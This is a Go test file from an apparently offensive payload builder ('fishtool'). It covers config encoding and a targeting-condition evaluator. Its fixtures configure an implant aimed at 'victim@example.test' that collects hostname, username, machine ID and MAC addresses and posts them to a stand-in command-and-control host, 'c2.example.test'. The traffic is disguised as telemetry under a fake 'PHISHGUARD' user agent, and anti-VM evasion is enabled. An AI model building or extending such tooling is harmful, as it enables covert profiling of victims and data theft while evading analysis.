package build

import (
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"hash/crc32"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"fishtool/internal/payload/model"
)

type conditionVector struct {
	Name   string         `json:"name"`
	Node   model.ConditionNode `json:"node"`
	Fields map[string]any `json:"fields"`
	Want   bool           `json:"want"`
}

type programVectors struct {
	Version    int               `json:"version"`
	Payload    ConfigPayload     `json:"payload"`
	BlockHex   string            `json:"config_block_hex"`
	PayloadHex string            `json:"payload_tlv_hex"`
	PayloadLen int               `json:"payload_len"`
	CRC32      uint32            `json:"crc32_ieee"`
	Conditions []conditionVector `json:"conditions"`
}

func ptrNode(n model.ConditionNode) *model.ConditionNode { return &n }

func vectorConfigPayload() ConfigPayload {
	pub := make([]byte, 65)
	pub[0] = 0x04
	for i := 1; i < len(pub); i++ {
		pub[i] = byte(i)
	}
	prog := Program{
		Version:       ProgramVersion,
		ClientVersion: RuntimeVersion,
		SourceMode:    "declarative",
		Runtime:       model.RuntimeOptions{ExecutionTimeoutSec: 120, AntiVM: true},
		Modules: []ProgramModule{
			{ID: "id", Type: "system.identity", Fields: []string{"hostname", "username", "machine_id_hash"}, Params: json.RawMessage(`{}`)},
			{ID: "net", Type: "system.network", Fields: []string{"mac_addresses"}, Params: json.RawMessage(`{}`)},
		},
		Actions: []ProgramAction{
			{
				Type: "collect", Params: json.RawMessage(`{"instances":["id","net"]}`), OnError: "abort",
				When: ptrNode(model.ConditionNode{
					Op: "and",
					Nodes: []model.ConditionNode{
						{Op: "eq", LHS: &model.ValueRef{Field: "env.has_desktop"}, RHS: true},
						{Op: "not", Nodes: []model.ConditionNode{
							{Op: "exists", LHS: &model.ValueRef{Field: "id.missing"}},
						}},
					},
				}),
			},
			{Type: "send", Params: json.RawMessage(`{"what":"events"}`), OnError: "continue"},
		},
	}
	return ConfigPayload{
		PayloadID:   "0123456789abcdef0123456789abcdef",
		TargetLabel: "victim@example.test",
		ExpiresAt:   1893456000000,
		Endpoint: EndpointConfig{
			Host: "c2.example.test", Port: 443, KeyID: "0123456789abcdef0123456789abcdef",
			ServerPubB64: base64.RawURLEncoding.EncodeToString(pub),
		},
		Transport: TransportConfig{
			Method: "POST", Path: "/api/v1/telemetry", Codec: "json_b64",
			UserAgent: "PHISHGUARD-Runtime/4.0",
			Headers:   map[string]string{"X-Trace": "abc", "Accept": "application/json"},
			Response:  model.ResponsePolicy{MaxRetries: 3, BaseBackoffMs: 1000, MaxBackoffMs: 30000, Jitter: true},
		},
		Program: prog,
	}
}

func conditionVectors() []conditionVector {
	return []conditionVector{
		{Name: "missing-eq", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "x"}, Fields: map[string]any{}, Want: false},
		{Name: "missing-neq-nonnull", Node: model.ConditionNode{Op: "neq", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "x"}, Fields: map[string]any{}, Want: true},
		{Name: "missing-neq-null", Node: model.ConditionNode{Op: "neq", LHS: &model.ValueRef{Field: "id.hostname"}}, Fields: map[string]any{}, Want: false},
		{Name: "missing-exists", Node: model.ConditionNode{Op: "exists", LHS: &model.ValueRef{Field: "id.hostname"}}, Fields: map[string]any{}, Want: false},
		{Name: "present-exists", Node: model.ConditionNode{Op: "exists", LHS: &model.ValueRef{Field: "id.hostname"}}, Fields: map[string]any{"id.hostname": "host1"}, Want: true},
		{Name: "type-mismatch-string-int", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "os.build"}, RHS: "19045"}, Fields: map[string]any{"os.build": 19045}, Want: false},
		{Name: "int-eq", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "os.build"}, RHS: 19045}, Fields: map[string]any{"os.build": 19045}, Want: true},
		{Name: "int-neq", Node: model.ConditionNode{Op: "neq", LHS: &model.ValueRef{Field: "os.build"}, RHS: 19044}, Fields: map[string]any{"os.build": 19045}, Want: true},
		{Name: "bool-eq", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "env.is_admin"}, RHS: true}, Fields: map[string]any{"env.is_admin": true}, Want: true},
		{Name: "bool-eq-int-mismatch", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "env.is_admin"}, RHS: 1}, Fields: map[string]any{"env.is_admin": true}, Want: false},
		{Name: "case-insensitive-eq", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "id.domain"}, RHS: "ACME", CaseInsensitive: true}, Fields: map[string]any{"id.domain": "acme"}, Want: true},
		{Name: "case-sensitive-eq", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "id.domain"}, RHS: "ACME"}, Fields: map[string]any{"id.domain": "acme"}, Want: false},
		{Name: "case-insensitive-contains", Node: model.ConditionNode{Op: "contains", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "FIN", CaseInsensitive: true}, Fields: map[string]any{"id.hostname": "ws-finance-01"}, Want: true},
		{Name: "case-sensitive-contains", Node: model.ConditionNode{Op: "contains", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "FIN"}, Fields: map[string]any{"id.hostname": "ws-finance-01"}, Want: false},
		{Name: "regex-match", Node: model.ConditionNode{Op: "regex", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "^ws-[a-z]+-[0-9]{2}$"}, Fields: map[string]any{"id.hostname": "ws-finance-01"}, Want: true},
		{Name: "regex-miss", Node: model.ConditionNode{Op: "regex", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: "^srv-"}, Fields: map[string]any{"id.hostname": "ws-finance-01"}, Want: false},
		{Name: "regex-missing", Node: model.ConditionNode{Op: "regex", LHS: &model.ValueRef{Field: "id.hostname"}, RHS: ".*"}, Fields: map[string]any{}, Want: false},
		{Name: "nested-and-or-not", Node: model.ConditionNode{Op: "or", Nodes: []model.ConditionNode{
			{Op: "and", Nodes: []model.ConditionNode{
				{Op: "eq", LHS: &model.ValueRef{Field: "id.username"}, RHS: "alice"},
				{Op: "neq", LHS: &model.ValueRef{Field: "id.domain"}, RHS: "OTHER"},
			}},
			{Op: "not", Nodes: []model.ConditionNode{{Op: "exists", LHS: &model.ValueRef{Field: "id.username"}}}},
		}}, Fields: map[string]any{"id.username": "bob", "id.domain": "ACME"}, Want: false},
		{Name: "nested-not-true", Node: model.ConditionNode{Op: "not", Nodes: []model.ConditionNode{{Op: "eq", LHS: &model.ValueRef{Field: "id.username"}, RHS: "alice"}}}, Fields: map[string]any{"id.username": "bob"}, Want: true},
		{Name: "rhs-field-equal", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "a.x"}, RHS: map[string]any{"field": "b.y"}}, Fields: map[string]any{"a.x": "same", "b.y": "same"}, Want: true},
		{Name: "rhs-field-different", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "a.x"}, RHS: map[string]any{"field": "b.y"}}, Fields: map[string]any{"a.x": "same", "b.y": "other"}, Want: false},
		{Name: "rhs-field-missing", Node: model.ConditionNode{Op: "eq", LHS: &model.ValueRef{Field: "a.x"}, RHS: map[string]any{"field": "b.missing"}}, Fields: map[string]any{"a.x": "same"}, Want: false},
		{Name: "gt-true", Node: model.ConditionNode{Op: "gt", LHS: &model.ValueRef{Field: "os.build"}, RHS: 19000}, Fields: map[string]any{"os.build": 19045}, Want: true},
		{Name: "gt-type-mismatch", Node: model.ConditionNode{Op: "gt", LHS: &model.ValueRef{Field: "os.build"}, RHS: "19000"}, Fields: map[string]any{"os.build": 19045}, Want: false},
		{Name: "lte-false", Node: model.ConditionNode{Op: "lte", LHS: &model.ValueRef{Field: "os.build"}, RHS: 19000}, Fields: map[string]any{"os.build": 19045}, Want: false},
		{Name: "neq-equal-false", Node: model.ConditionNode{Op: "neq", LHS: &model.ValueRef{Field: "id.domain"}, RHS: "acme", CaseInsensitive: true}, Fields: map[string]any{"id.domain": "ACME"}, Want: false},
		{Name: "contains-type-mismatch", Node: model.ConditionNode{Op: "contains", LHS: &model.ValueRef{Field: "os.build"}, RHS: "90"}, Fields: map[string]any{"os.build": 19045}, Want: false},
	}
}

func TestProgramVectorsConfigAndConditions(t *testing.T) {
	if ConfigMaxPayload != 262144 {
		t.Fatalf("ConfigMaxPayload = %d, want 262144", ConfigMaxPayload)
	}
	payload := vectorConfigPayload()
	block, err := EncodeConfigBlock(payload)
	if err != nil {
		t.Fatal(err)
	}
	body, err := EncodeConfigTLV(payload)
	if err != nil {
		t.Fatal(err)
	}
	vf := programVectors{
		Version: 4, Payload: payload,
		BlockHex: hex.EncodeToString(block), PayloadHex: hex.EncodeToString(body),
		PayloadLen: len(body), CRC32: crc32.ChecksumIEEE(body),
		Conditions: conditionVectors(),
	}
	if len(vf.Conditions) < 20 {
		t.Fatalf("need at least 20 condition vectors, have %d", len(vf.Conditions))
	}
	path := filepath.Join("..", "proto", "testdata", "program_vectors_v4.json")
	if os.Getenv("UPDATE_VECTORS") == "1" {
		raw, merr := json.MarshalIndent(vf, "", "  ")
		if merr != nil {
			t.Fatal(merr)
		}
		if werr := os.WriteFile(path, append(raw, '\n'), 0o644); werr != nil {
			t.Fatal(werr)
		}
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read vectors: %v", err)
	}
	var disk programVectors
	if err := json.Unmarshal(raw, &disk); err != nil {
		t.Fatal(err)
	}
	if disk.Version != 4 || disk.BlockHex == "" || len(disk.Conditions) < 20 {
		t.Fatalf("unexpected program vector file")
	}
	diskBlock, err := hex.DecodeString(disk.BlockHex)
	if err != nil {
		t.Fatal(err)
	}
	if string(diskBlock) != string(block) {
		t.Fatal("config block encoding drifted from vectors")
	}
	if len(diskBlock) < ConfigHeaderLen {
		t.Fatal("short block")
	}
	if got := crc32.ChecksumIEEE(diskBlock[ConfigHeaderLen:]); got != disk.CRC32 {
		t.Fatalf("crc vector mismatch: %d != %d", got, disk.CRC32)
	}
	decoded, err := DecodeConfigBlock(diskBlock)
	if err != nil {
		t.Fatalf("decode vector block: %v", err)
	}
	if !reflect.DeepEqual(decoded, payload) {
		t.Fatalf("decoded payload mismatch:\n got=%+v\nwant=%+v", decoded, payload)
	}
	if strings.TrimSpace(decoded.TargetLabel) != payload.TargetLabel {
		t.Fatal("target label mismatch")
	}
	for _, cv := range disk.Conditions {
		got := model.EvalConditionMap(&cv.Node, cv.Fields)
		if got != cv.Want {
			t.Errorf("condition %s = %v, want %v", cv.Name, got, cv.Want)
		}
	}
}

func TestConfigBlockCapacityBoundary(t *testing.T) {
	payload := vectorConfigPayload()
	payload.Program.Actions = []ProgramAction{{Type: "send", Params: json.RawMessage(`{"blob":"` + strings.Repeat("a", ConfigMaxPayload) + `"}`)}}
	if _, err := EncodeConfigBlock(payload); err == nil {
		t.Fatal("oversized config payload should be rejected")
	}
	payload.Program.Actions = []ProgramAction{{Type: "send", Params: json.RawMessage(`{"what":"events"}`)}}
	block, err := EncodeConfigBlock(payload)
	if err != nil {
		t.Fatal(err)
	}
	if len(block) > ConfigCapacity {
		t.Fatalf("block exceeds capacity: %d > %d", len(block), ConfigCapacity)
	}
}
